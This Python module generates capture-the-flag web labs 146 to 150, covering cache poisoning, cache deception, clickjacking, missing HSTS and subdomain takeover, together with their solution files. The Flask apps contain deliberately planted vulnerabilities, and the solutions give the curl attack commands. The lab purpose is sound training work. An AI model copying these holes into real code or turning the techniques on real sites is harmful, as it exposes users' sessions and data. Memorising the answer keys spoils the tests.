"""Cache poisoning / clickjacking / TLS misconfig (146-150)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # 146 — Cache poisoning via Host header
    def emit_146(s):
        app = BOT + '''
app = Flask(__name__)
CACHE = {}

def cached_response(path):
    if path in CACHE: return CACHE[path]
    resp = make_response(f'<script src="http://{request.host}/malicious.js"></script>')
    CACHE[path] = resp
    return resp

@app.route("/")
def home(): return "Cache poisoned via Host: evil.attacker"

@app.route("/page")
def page(): return cached_response("/page")

@app.route("/malicious.js")
def m():
    if request.cookies.get("session") == ADMIN_COOKIE:
        STATE["captured"] = True
    return "// js", 200, {"Content-Type":"application/javascript"}

@app.route("/report", methods=["POST","GET"])
def rpt():
    if request.method=="POST":
        u=request.form.get("url",""); QUEUE.append(u) if u else None
        return "ok"
    return '<form method=post><input name=url></form>'

@app.route("/flag-status")
def fs(): return (FLAG, 200) if STATE.get("captured") else ("not yet", 425)
@app.route("/healthz")
def hz(): return "ok"
''' + mainb()
        d = wf(s, app, reqs=RFR)
        body = ("Poison cache: `curl -H 'Host: 127.0.0.1' http://localhost:8146/page`. Then admin visits /page → fetches /malicious.js → /flag-status flips.")
        write(d / "solution.md", sol(s, body))
    D["146"] = emit_146

    # 147 — Web cache deception
    def emit_147(s):
        app = '''import time
from flask import Flask, request
app=Flask(__name__)
FLAG=open("/flag.txt").read().strip()
CACHE={}

@app.route("/account")
def account():
    sess = request.cookies.get("session","")
    body = f"hello {sess} — your flag is {FLAG}" if sess else "hello guest"
    # naive cache: caches by path, even if path ends with .css
    if request.path.endswith(".css"):
        CACHE[request.path] = body
    return body

@app.route("/account/profile.css")
def cssed():
    if request.path in CACHE: return CACHE[request.path]
    return account()

@app.route("/cache/<path:p>")
def show(p): return CACHE.get("/"+p, "no")

@app.route("/")
def home(): return "Visit /account/profile.css with admin session, then /cache/account/profile.css"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("Make admin visit `/account/profile.css` (the framework still serves /account but caches under .css). Then read /cache/account/profile.css.\nFor the lab, send admin cookie via `Cookie: session=admin-marker` to /account/profile.css; then GET /cache/account/profile.css.")
        write(d / "solution.md", sol(s, body))
    D["147"] = emit_147

    # 148 — Clickjacking
    def emit_148(s):
        app = BOT + '''
app = Flask(__name__)

@app.route("/admin/danger")
def danger():
    # No X-Frame-Options. If admin clicks, captures.
    if request.cookies.get("session") == ADMIN_COOKIE and request.args.get("confirm")=="1":
        STATE["captured"] = True
    return '<form><input type=hidden name=confirm value=1><button>Confirm</button></form>'

@app.route("/report", methods=["POST","GET"])
def rpt():
    if request.method=="POST":
        u=request.form.get("url","");
        if u: QUEUE.append(u); return "ok"
        return "miss"
    return '<form method=post><input name=url></form>'

@app.route("/flag-status")
def fs(): return (FLAG, 200) if STATE.get("captured") else ("not yet", 425)
@app.route("/")
def home(): return "Embed /admin/danger?confirm=1 in iframe"
@app.route("/healthz")
def hz(): return "ok"
''' + mainb()
        d = wf(s, app, reqs=RFR)
        body = "Submit `http://127.0.0.1:80/admin/danger?confirm=1` (the bot follows directly; in real life clickjacking would use an iframe overlay)."
        write(d / "solution.md", sol(s, body))
    D["148"] = emit_148

    # 149 — Missing HSTS
    def emit_149(s):
        app = '''from flask import Flask, request
app=Flask(__name__)
FLAG=open("/flag.txt").read().strip()

@app.route("/check")
def c():
    # Lab: server returns FLAG only if X-Forwarded-Proto is http (i.e., no HSTS strip)
    if request.headers.get("X-Forwarded-Proto","http") == "http":
        return FLAG
    return "https"

@app.route("/")
def home(): return "GET /check with X-Forwarded-Proto: http"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "`curl -H 'X-Forwarded-Proto: http' http://localhost:8149/check`."
        write(d / "solution.md", sol(s, body))
    D["149"] = emit_149

    # 150 — Subdomain takeover (simulated)
    def emit_150(s):
        app = BOT + '''
app = Flask(__name__)
CLAIMED = {"host": None}

@app.route("/provider/claim", methods=["POST"])
def claim():
    h = request.form.get("host","")
    CLAIMED["host"] = h
    return f"claimed {h}"

@app.route("/dev")
def dev():
    if request.cookies.get("session") == ADMIN_COOKIE and CLAIMED["host"] == "dev.acme.lab":
        STATE["captured"] = True
        return "ok"
    return "no"

@app.route("/report", methods=["POST","GET"])
def rpt():
    if request.method=="POST":
        u=request.form.get("url","");
        if u: QUEUE.append(u); return "ok"
        return "miss"
    return '<form method=post><input name=url></form>'

@app.route("/flag-status")
def fs(): return (FLAG, 200) if STATE.get("captured") else ("not yet", 425)
@app.route("/")
def home(): return "Claim dev.acme.lab via /provider/claim, then admin visits /dev"
@app.route("/healthz")
def hz(): return "ok"
''' + mainb()
        d = wf(s, app, reqs=RFR)
        body = ("```\n"
                "curl -d 'host=dev.acme.lab' http://localhost:8150/provider/claim\n"
                "curl -d url=http://127.0.0.1:80/dev http://localhost:8150/report\n"
                "curl http://localhost:8150/flag-status\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["150"] = emit_150
